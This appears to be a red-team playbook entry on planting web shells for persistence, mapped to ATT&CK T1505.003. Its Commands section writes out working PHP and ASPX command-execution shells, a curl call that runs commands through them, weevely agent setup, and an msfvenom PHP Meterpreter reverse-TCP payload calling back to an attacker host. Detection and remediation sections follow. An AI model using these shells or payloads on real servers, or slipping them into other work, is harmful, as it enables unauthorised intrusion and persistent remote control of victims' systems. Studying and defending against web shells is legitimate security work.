---
id: PERS-WEBSHELL
title: "Web Shell Deployment"
category: persistence
attack: ["T1505.003"]
platforms: ["web", "linux", "windows"]
tags: ["webshell", "php", "aspx", "jsp", "rce"]
tools: ["weevely", "msfvenom", "curl"]
risk: high
---
# Web Shell Deployment

> **ATT&CK:** T1505.003 · **Category:** Persistence · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

Plants a server-side script (PHP/ASPX/JSP) in a web application's document root so commands can be run through HTTP requests, surviving as long as the page stays on disk and the web service runs. Operators drop web shells after an upload flaw or application RCE to maintain a hands-on-keyboard foothold on an exposed server. It is common in external VAPT and red-team work because access rides over ports 80/443 that are already permitted inbound.

## Commands

```bash
# Minimal PHP web shell dropped into the web root (classic HackTricks/PayloadsAllTheThings example).
echo '<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} ?>' > /var/www/html/<NAME>.php
# Execute a command through the planted shell via a GET parameter.
curl 'http://<TARGET>/<NAME>.php?cmd=id'
# Generate an obfuscated, password-protected PHP agent (lower-signature than a raw one-liner).
weevely generate <PASSWORD> ./<NAME>.php
# Connect to the deployed weevely agent for an interactive session.
weevely http://<TARGET>/<NAME>.php <PASSWORD>
# Generate a Meterpreter PHP payload to pair the web shell with a C2 session.
msfvenom -p php/meterpreter_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o <NAME>.php
# ASPX equivalent for an IIS/.NET target.
printf '<%%@ Page Language="C#" %%><%% System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"]); %%>' > C:\inetpub\wwwroot\<NAME>.aspx
```

## Detection & OPSEC

A new executable file in the web root is caught by FIM (and by the fact that the web user usually should not be writing to served directories). Web server access logs (Apache/Nginx access.log, IIS W3SVC) record requests to the shell — anomalous filenames, cmd= parameters, long base64/URL-encoded bodies, and odd User-Agents are strong indicators. The highest-fidelity signal is the web service account (www-data/apache or w3wp.exe) spawning cmd.exe/bash/sh, an unusual parent-child relationship that EDR and Sysmon (Event ID 1) flag immediately. WAFs detect web-shell request patterns, and AV/YARA signatures exist for weevely, China Chopper, and common one-liners. Expect outbound connections if paired with a reverse payload. Very noisy and heavily hunted.

## Remediation

Run FIM/AV/YARA against all web roots and alert on any new or modified .php/.jsp/.aspx file; mount upload and served directories no-execute and keep user uploads out of the executable web path. Run the web service under a least-privilege account that cannot spawn command interpreters, and in PHP set disable_functions=system,exec,shell_exec,passthru,popen,proc_open plus open_basedir. Deploy a WAF with web-shell rules, enable detailed web access logging to a SIEM, and alert on web-service processes spawning shells or making outbound connections. Patch the underlying upload/RCE vulnerabilities that allow the drop, and restrict write permissions on document roots. See NSA/CISA guidance for detection content (web-shell YARA, Splunk/Sysmon analytics).

## References

- https://attack.mitre.org/techniques/T1505/003/
- https://github.com/nsacyber/Mitigating-Web-Shells
- https://book.hacktricks.xyz/network-services-pentesting/pentesting-web

